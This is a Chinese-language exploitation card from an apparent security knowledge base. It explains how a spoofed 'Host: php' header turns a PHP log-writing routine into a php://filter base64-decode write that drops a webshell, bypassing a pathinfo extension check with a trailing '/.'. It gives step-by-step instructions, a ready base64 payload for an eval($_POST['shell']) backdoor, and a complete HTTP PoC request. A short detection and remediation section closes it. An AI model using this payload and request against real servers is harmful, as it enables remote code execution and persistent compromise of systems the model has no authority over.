---
id: web-php-rce-server-name-host-prefix-filter-base64-write-webshell
title: Host 头控制 SERVER_NAME 拼出 php://filter 前缀：log 参数以 write=convert.base64-decode 解码写 webshell，`/.` 绕过 pathinfo 后缀检查
type: scenario
domain: web
path: web/php/rce
technique: server-name-host-prefix-php-filter-base64-decode-write-webshell
tags:
- web
- php
- rce
- php-filter
- host-header
- base64-decode
- pathinfo
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:50:28+08:00'
  notes: '已对照原文与图03-04核对：Host: php 使 SERVER_NAME 成为协议前缀，与 log=://filter/write=convert.base64-decode/resource=.../shell.php/. 拼成 php://filter；domain 中 base64 串（YWFhYTw/cGhw...，48 字符、4 的倍数，解码为 aaaa<?php eval($_POST[''shell'']); //*）经 dig 回显进入 output，htmlspecialchars 不改变 base64 字符；pathinfo 因末尾 /. 取不到扩展名绕过黑名单，图04 落盘内容一致。原文未标注组件版本，affected_versions 省略正确。'
url: /docs/web/php/rce/web-php-rce-server-name-host-prefix-filter-base64-write-webshell/
draft: false
kb_aliases:
- Host 头拼 php://filter
- SERVER_NAME 协议前缀
- log 参数写 filter 资源
- convert.base64-decode 写 shell
- pathinfo /. 绕过
- phpmagic
---

## 一句话结论

代码把 `$_SERVER['SERVER_NAME']` 拼到用户可控的 `log` 参数前面再交给 `file_put_contents` 时，可用 `Host: php` 让 `SERVER_NAME` 变成 `php`，与 `log=://filter/write=convert.base64-decode/resource=/path/shell.php/.` 拼成完整的 `php://filter` 流；末尾 `/.` 让 `pathinfo()` 取不到扩展名从而绕过脚本后缀检查，写入时 `convert.base64-decode` 把命令输出里夹带（或 `domain` 参数提供）的 base64 解码成 PHP 代码，落成可访问的 webshell。

## 原理

- **协议前缀可控**：`$log_name = $_SERVER['SERVER_NAME'] . $log_name;` 中 `SERVER_NAME` 在 Apache/nginx 默认配置下取自请求的 `Host` 头（UseCanonicalName off 时）。`Host: php` 使前缀变为 `php`，攻击者再让 `log` 以 `://filter/...` 开头，两者拼接即得到 `php://filter/...` 包装器，`file_put_contents` 的写入目标从普通文件变成过滤器流。
- **`convert.base64-decode` 做载荷转换**：`php://filter/write=convert.base64-decode/resource=<目标文件>` 会先对写入数据做 base64 解码再写目标。解码器忽略所有非 base64 字符，因此只要写入内容里混有攻击者可控的 base64 串（本例 `domain` 参数被 `dig` 命令原样回显到 `$output`），即可在大量噪声中解出 `aaaa<?php eval($_POST['shell']); //*` 之类的 PHP 代码。
- **`/.` 绕过 pathinfo**：写入前有 `pathinfo($log_name, PATHINFO_EXTENSION)` 与 `['php','php3','php4','php5','phtml','pht']` 的比对。目标串以 `shell.php/.` 结尾时 `pathinfo` 的 basename 为 `.`、扩展名为空，不在黑名单中；而 POSIX 路径解析会归一化掉末尾的 `/.`，实际仍写入 `shell.php`。
- **base64 对齐要求**：解码按 4 字符一组，载荷 base64 长度必须是 4 的倍数，且 `==` 填充不能出现在中间（会破坏解码），原文用不带填充的字符串。
- **命令回显通道**：`$output` 来自 `shell_exec("dig -t A -q " . escapeshellarg($domain))` 并经 `htmlspecialchars`；把 base64 串放在 `domain` 里，dig 的报错/应答输出会带上它，正好成为写入流的 base64 载荷来源。

## 触发条件

- `file_put_contents`（或等价写函数）的目标字符串由 `SERVER_NAME` 等 Host 头可控值与用户参数拼接而成。
- 用户参数可包含 `://filter/...` 且未被协议白名单拦截；`allow_url_fopen`/filter 可用。
- 写文件前有基于 `pathinfo` 的后缀黑名单，且没有对路径做 `realpath`/规范化后再校验。
- 目标目录可写、位于 Web 根内并允许 PHP 解析；存在能把攻击者字符串带入写入内容的通道（命令回显、日志、错误信息等）。

## 利用步骤

1. 读源码确认 `$log_name = $_SERVER['SERVER_NAME'] . $log_name` 与 `file_put_contents($log_name, $output)`，以及 `pathinfo` 后缀检查。
2. 构造 base64 载荷（长度为 4 的倍数、无中间 `==`），例如 `aaaa<?php eval($_POST['shell']); //*` 对应 `YWFhYTw/cGhwIGV2YWwoJF9QT1NUWydzaGVsbCddKTsgLy8q`。
3. 让该 base64 串进入 `$output`：放进 `domain` 参数，`dig` 会把它回显到命令输出中。
4. 发送请求：`Host: php`，`domain=<base64>`，`log=://filter/write=convert.base64-decode/resource=/var/www/html/data/<md5(REMOTE_ADDR)>/shell.php/.`。
5. 访问 `http://target/data/<md5>/shell.php`，POST `shell=phpinfo();` 确认执行，再换一句话木马连接。

## PoC

```http
POST / HTTP/1.1
Host: php
Content-Type: application/x-www-form-urlencoded
Content-Length: 170

domain=YWFhYTw/cGhwIGV2YWwoJF9QT1NUWydzaGVsbCddKTsgLy8q&log=://filter/write=convert.base64-decode/resource=/var/www/html/data/daa6b8b28b2eda419112a887399ce9fc/shell.php/.
```

```text
# 落盘内容解码后: aaaa<?php eval($_POST['shell']); //*
GET /data/daa6b8b28b2eda419112a887399ce9fc/shell.php   # POST shell=phpinfo();
```

## 变体与关联

- **同类 filter 写文件**：[[web-php-file-inclusion-filter-chain-file-write-webshell]]（file_put_contents(file_get_contents) + filter chain 生成内容）、[[web-php-rce-put-contents-exit-prefix-base64-decode-webshell]]（固定死亡前缀用 base64-decode 剥离）；本卡的区别是协议前缀来自 Host 头拼接，载荷来自命令回显。
- **路径后缀绕过**：[[web-generic-file-upload-save-name-pathinfo-trailing-space]]（尾空格）、[[web-generic-file-upload-null-byte-path-truncation]]（NUL 截断）；本卡用 `/.` 让 pathinfo 取不到扩展名。
- **Host 头可控面**：`SERVER_NAME`、`HTTP_HOST` 常用于拼接 URL/路径，凡是进入文件、命令、模板的地方都要审计。
- **边界**：`SERVER_NAME` 不由 Host 头决定（UseCanonicalName on）、协议前缀被白名单固定、写入前做了 realpath 规范化或禁用 `php://` 时本链不成立。

## 检测与防御

- **修复**：不要把 Host 头/`SERVER_NAME` 拼进文件路径；写文件目标用固定目录 + 服务端生成文件名；后缀校验在 `realpath`/规范化后进行；禁用不必要的 `php://filter` 写入。
- **检测**：请求 `Host` 头为 `php`、`phar`、`data` 等协议名；参数中出现 `://filter`、`convert.base64-decode`、`resource=`；上传/日志目录出现内容为 PHP 代码的新文件。
- **测试侧提醒**：本卡为授权测试环境的利用方法，路径与目录必须按目标实际配置确认。
